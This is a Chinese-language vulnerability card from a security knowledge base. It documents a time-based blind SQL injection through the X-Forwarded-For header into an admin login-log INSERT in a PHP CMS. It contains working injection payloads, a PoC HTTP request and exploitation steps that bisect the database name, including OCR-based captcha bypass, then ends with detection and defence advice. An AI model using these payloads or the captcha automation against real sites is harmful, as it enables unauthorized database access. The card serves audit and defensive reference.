---
id: web-generic-sqli-xff-admin-login-log-insert-timeblind
title: X-Forwarded-For 写入管理员登录日志 INSERT：getIp 盲信请求头导致登录接口时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: xff-admin-login-log-insert-timeblind
tags:
- php
- cms
- sqli
- insert
- http-header
- x-forwarded-for
- time-blind
- code-audit
cve: []
severity: high
confidence: medium
affected_versions: v1.9（原文审计对象版本；未给出修复版本与影响区间）
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1197
  verified_at: '2026-12-13T23:41:31+08:00'
  notes: 已对照原文核对，getIp盲信XFF、admin_login_log的insert时间盲注payload与原文一致；写日志位于登录成功分支需有效凭据与验证码，卡内已注明
url: /docs/web/generic/sqli/web-generic-sqli-xff-admin-login-log-insert-timeblind/
draft: false
kb_aliases:
- XFF 登录日志注入
- getIp SQL 注入
- loginpass.php 注入
- admin_login_log 注入
- X-Forwarded-For 时间盲注
- 登录日志落库注入
---

## 一句话结论

登录接口用 `getIp()` 取客户端 IP，依次信任 `HTTP_CLIENT_IP`、`X-Forwarded-For`、`REMOTE_ADDR` 且不做格式校验；登录时把 `u_name/login_date/login_ip` 交给不转义的 `insert()` 写入 `admin_login_log`，ip 值原样拼进 `INSERT ... VALUES(...)`。把 `X-Forwarded-For` 设为 `1' and case when (ascii(mid((database()),1,1))<127) then (sleep(5)) else (1) end and '`，日志落库时即执行时间盲注。

## 原理

- **source**：`getIp()` 按 `HTTP_CLIENT_IP` → `HTTP_X_FORWARDED_FOR` → `REMOTE_ADDR` 顺序取值，只做 `strcasecmp(..., "unknown")` 比较，没有任何 IP 格式校验；攻击者设置 `X-Forwarded-For` 即可完全控制 `$login_ip`。
- **sink**：`loginpass.php` 登录流程把 `$login_ip` 放进 `$login_info` 数组，交给 `insert("admin_login_log", ...)`；封装对每个值仅加单引号、不转义，直接拼接 `INSERT INTO admin_login_log(u_name,login_date,login_ip) VALUES('...','...','<ip>')`。
- **注入形态**：payload 前后各补一个 `and '`，使拼接后的值成为完整布尔表达式：
  `VALUES(...,'1' and case when (ascii(mid((database()),1,1))<127) then (sleep(5)) else (1) end and '')`；
  条件为真时插入语句执行约 5 秒后返回，为假时立即返回，据此二分猜解。
- **可达性说明**：按原文展示的代码，日志 `insert` 位于“查询到匹配管理员记录”的成功分支（`if(!mysql_num_rows($result)==0)`），因此触发注入需要有效凭据（原文 PoC 以 `admin=1&password=1` 提交，应为测试环境有效账号），并且登录表单有图形验证码，需先通过验证码校验。也就是说，该注入点是“登录成功后写日志”时触发；同类系统若把 IP 写入失败日志/操作日志，则未认证也可能命中。
- **为什么成立**：开发者把请求头当作“系统元数据”信任，只防了账号密码参数，日志写入又沿用不转义的 insert 封装；HTTP 头是用户输入，信任边界画错。

## 触发条件

- 目标为存在同款 `getIp()` 信任头值 + `insert()` 值拼接的版本（原文审计对象 v1.9）。
- 能通过登录表单前置校验：图形验证码识别正确，且（按原文代码）持有有效管理员凭据以进入写日志分支。
- MySQL 数据库；时间盲注无需错误回显。
- 头值未被前置代理丢弃或改写（直连目标时 `X-Forwarded-For` 任意可控）。

## 利用步骤

1. 访问验证码接口取图，用 OCR（灰度 + 二值化 + pytesseract）识别，或人工识别；验证码错误时重新取图重试。
2. 携带 `X-Forwarded-For: 1' and case when (1=1) then (sleep(5)) else (1) end and '` 提交登录表单，确认响应延迟约 5 秒；`1=2` 时无延迟。
3. 按 `length(database())` 猜长度，再对每位用 `ascii(mid((database()),i,1))<mid` 二分猜解库名；脚本对“验证码输入有误”的响应递归重试。
4. 扩展到 information_schema、管理员表、其他业务表；或改用布尔/报错形式（若错误回显开启）。

## PoC

```http
POST /system/loginpass.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
X-Forwarded-For: 1' and case when (ascii(mid((database()),1,1))<127) then (sleep(5)) else (1) end and '

admin=1&password=1&checkcode=<识别出的验证码>
```

自动化要点：`requests.Session()` 保持会话；先 GET 验证码接口下载图片，PIL 转灰度、阈值 150 二值化后 `pytesseract.image_to_string`；响应含“验证码输入有误”时重新识别并重发；用响应耗时是否超过阈值判定条件真假。

## 变体与关联

- 变体：`Client-IP`、`X-Real-IP` 等头同样可能被 getIp 类函数信任；日志写入点换成注册、留言、支付回调失败日志时触发条件不同。
- 关联：[[web-generic-sqli-http-header-injection]]（请求头作为注入点的通用卡）；[[web-generic-sqli-jizhicms-message-getip-cdn-src-ip-insert]]（GetIP 信任 CDN-SRC-IP 头写入留言 INSERT，报错注入）；[[web-generic-sqli-xff-sms-failure-log-insert]]（XFF 写入短信失败日志，需先制造发送失败）；[[web-generic-sqli-lylme-client-ip-insert-timeblind]]（Client-Ip 写入申请 INSERT，时间盲注）。
- 边界：日志写入改为参数化、头值做 IP 校验、WAF 覆盖请求头、无有效凭据且无未认证日志分支时失效。

## 检测与防御

- 检测：`X-Forwarded-For` 等头中出现 `'`、`case when`、`sleep(`、`and '` 等特征；登录接口响应时间呈 5 秒双峰；同一来源高频刷新验证码并伴随登录失败；`admin_login_log.ip` 字段出现非 IP 字符。
- 防御：`getIp()` 用 `filter_var($ip, FILTER_VALIDATE_IP)` 校验，只信任可信代理链；所有写库统一参数化；日志表的 IP 字段使用专门类型并校验；生产关闭错误回显；验证码服务端一次性校验并限频。
